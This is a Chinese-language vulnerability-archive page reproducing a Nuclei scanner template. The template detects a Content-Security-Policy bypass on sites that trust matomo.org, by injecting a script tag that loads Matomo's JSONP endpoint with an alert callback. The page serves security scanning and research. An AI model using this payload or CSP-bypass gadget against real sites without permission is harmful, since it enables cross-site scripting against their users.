---
title: 'matomo-demo-csp-bypass: Content-Security-Policy Bypass - Matomo Demo'
cve: ''
severity: 中危
type: ''
vendor: ''
product: matomodemo
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/matomo-demo-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/dw_0J2pWlFc09mRslTVSf2tJjfSe42xfv_SjLc0wMgRjldOSr6YeivjK4APdK6W-k5BQbhDB2mx4VWt6RDhU9u1hiTiTpFOg4BC1nFurY7vQaiw
references:
- https://matomo.org/faq/general/faq_20904/
- https://forum.matomo.org/t/content-security-policy-csp-issue-blocking-many-functionalities/32220
- https://xdeb.org/post/2020/content-security-policy-headers-when-using-matomo-or-google-analytics/
- https://github.com/matomo-org/matomo/issues/17773
- https://forum.matomo.org/t/problems-with-tight-csp-policies/28405
- https://forum.matomo.org/t/answered-content-security-policy-support/4217
- https://demo.matomo.cloud/
- https://github.com/matomo-org/matomo/issues/11720
---

# matomo-demo-csp-bypass: Content-Security-Policy Bypass - Matomo Demo

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dw_0J2pWlFc09mRslTVSf2tJjfSe42xfv_SjLc0wMgRjldOSr6YeivjK4APdK6W-k5BQbhDB2mx4VWt6RDhU9u1hiTiTpFOg4BC1nFurY7vQaiw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：matomodemo
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: matomo-demo-csp-bypass

info:
  name: Content-Security-Policy Bypass - Matomo Demo
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,matomo-demo,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "matomo.org"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: matomo_demo_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://demo.matomo.cloud/?module=API&method=Overlay.getTranslations&idSite=1&format=JSON&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "matomo_demo_csp_xss == true"
# digest: 490a0046304402206ed0a3500477e1b83f648bbef66aae3e447fb818d1290e3fc16520ee3b8d164402202049975f28a3a927d0574bc837f2756e7c9c4c9b5f8d0cd230e33833db21c28b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_matomo-demo-csp-bypass-content-security-policy-bypass-matomo-demo.yaml`](../../pocs/2025/2025_matomo-demo-csp-bypass-content-security-policy-bypass-matomo-demo.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/matomo-demo-csp-bypass.yaml
- https://matomo.org/faq/general/faq_20904/
- https://forum.matomo.org/t/content-security-policy-csp-issue-blocking-many-functionalities/32220
- https://xdeb.org/post/2020/content-security-policy-headers-when-using-matomo-or-google-analytics/
- https://github.com/matomo-org/matomo/issues/17773
- https://forum.matomo.org/t/problems-with-tight-csp-policies/28405
- https://forum.matomo.org/t/answered-content-security-policy-support/4217
- https://demo.matomo.cloud/
- https://github.com/matomo-org/matomo/issues/11720
